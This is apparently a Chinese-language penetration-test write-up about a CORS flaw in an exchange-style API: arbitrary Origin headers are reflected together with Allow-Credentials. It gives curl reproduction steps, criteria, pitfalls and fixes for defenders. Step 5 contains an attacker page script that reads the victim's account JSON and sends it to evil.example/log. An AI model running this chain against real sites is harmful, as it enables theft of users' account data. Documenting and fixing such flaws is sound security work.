## CORS 无 Origin 白名单：任意 Origin 反射 + Allow-Credentials

### 前置条件
- 目标 API 与前端不同站/不同子域，或前端同站但存在可被利用的兄弟域/XSS。
- 网关（cloudflare/nginx/apisix/自研 applogic）在返回 401/403 之前就已写入 CORS 头——很多网关的 CORS 中间件在最外层，鉴权在其后，所以未登录端点同样反射。
- 需要能设置 Origin 头（curl 默认可设；浏览器由页面 Origin 决定）。

### 复现步骤

#### 1. 基线：确认没有 ACAO（排除「本来就有通配 *」）
```bash
T=https://TARGET
curl --noproxy '*' -sS -D - -o /dev/null "$T/api/v2/barong/resource/users/me"
# 期望：HTTP/2 401，响应头中【没有】 access-control-allow-origin
```

#### 2. 反射：任意 Origin 被逐字回显 + 允许携带凭据
```bash
curl --noproxy '*' -sS -D - -o /dev/null "$T/api/v2/barong/resource/users/me" \
  -H 'Origin: https://evil.example'
```
期望响应头：
```
HTTP/2 401
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-expose-headers: total, page, x-csrf-token
```
响应体：`{"errors":["authz.invalid_session"]}`

#### 3. 无白名单验证：null 与随机域
```bash
curl --noproxy '*' -sS -D - -o /dev/null "$T/api/v2/applogic/management/currencies" -H 'Origin: null'
# 期望：access-control-allow-origin: null  +  access-control-allow-credentials: true

curl --noproxy '*' -sS -D - -o /dev/null "$T/api/v2/applogic/management/currencies" -H 'Origin: https://a1b2c3.example'
# 同样逐字反射 → 证明是反射而非域名匹配
```
`Origin: null` 命中说明沙箱 iframe（`sandbox`）、`data:`/`file://` 页面也能读响应。

#### 4. 预检是否放行（决定能否发写操作/自定义头）
```bash
curl --noproxy '*' -sS -D - -o /dev/null -X OPTIONS "$T/api/v2/barong/resource/users/me" \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization'
```
期望：`HTTP/2 200`，反射 ACAO/ACAC，`access-control-allow-methods: PUT, GET, POST, DELETE, PATCH`。
注意看 `access-control-allow-headers`：若**不含 authorization**，跨站发包无法带自定义 Bearer 头，链路只能依赖 cookie 会话。

#### 5. 浏览器侧闭环
攻击者页面 `https://evil.example/c.html`：
```html
<script>
fetch('https://TARGET/api/v2/barong/resource/users/me', {credentials:'include'})
  .then(r => r.text())
  .then(d => fetch('https://evil.example/log?d=' + encodeURIComponent(d), {mode:'no-cors'}));
</script>
```
在 DevTools Network 中确认该请求的响应体可被脚本读取（无 CORS 报错）。
- 若受害者已登录且会话 cookie 可跨站携带 → `d` 为账户真实 JSON；
- 若不可携带 → 仍能稳定拿到 `{"errors":["authz.invalid_session"]}`，完成端点存在性/鉴权类型 oracle。

### 判据汇总
| 项 | 成立条件 |
|---|---|
| 反射 | 响应 ACAO == 请求 Origin（逐字，含 null/随机域） |
| 凭据 | 同时出现 `Access-Control-Allow-Credentials: true` |
| 无白名单 | 基线无 ACAO；随机域与 null 均被反射 |
| 预检 | OPTIONS 200 且反射 ACAO/ACAC；记录 allow-methods / allow-headers |
| 可利用性 | 已登录数据泄露还需会话 cookie 可跨站携带（SameSite=None）或同站兄弟域/XSS |

### 失败/误判的常见原因
- **误判为通配**：若返回的是 `Access-Control-Allow-Origin: *`，则浏览器禁止与 credentials 共用，危害仅限无凭据公开数据，不能算本条。
- **只看 200 端点**：很多实现只在成功响应加 CORS 头。反过来，本条的关键是 **401/403 也带 ACAO**，说明 CORS 在鉴权外层。
- **预检被缓存或 CDN 处理**：Cloudflare 等边缘可能直接回答 OPTIONS；要确认反射源是回源网关（比对 `cf-cache-status`、`server`）。
- **把 Oracle 当数据泄露**：仅有错误体时只能证明端点存在与鉴权类型，定级别拔高。
- **忽略 SameSite**：本轮实测下发的设备 cookie 为 `Domain=.ex5.com; SameSite=Lax; Secure; HttpOnly`，跨站 fetch 不会带上它；要升级为账户数据读取，必须找到 SameSite=None 的会话 cookie，或同 eTLD+1 内的可利用兄弟域。
- **Authorization 头不在 allow-headers**：跨站无法携带自定义认证头，写操作链路需另找 cookie/CSRF 通道。

### 修复建议（给防守方）
- 用严格的 Origin 白名单替换反射逻辑，拒绝 `null`；不要回显请求 Origin。
- 在响应中加 `Vary: Origin`（避免缓存污染把 A 站响应喂给 B 站）。
- 若不需要跨域携带凭据，去掉 `Access-Control-Allow-Credentials: true`。
- 会话 cookie 明确 `SameSite=Lax/Strict` + `__Host-` 前缀，切断跨站携带路径。
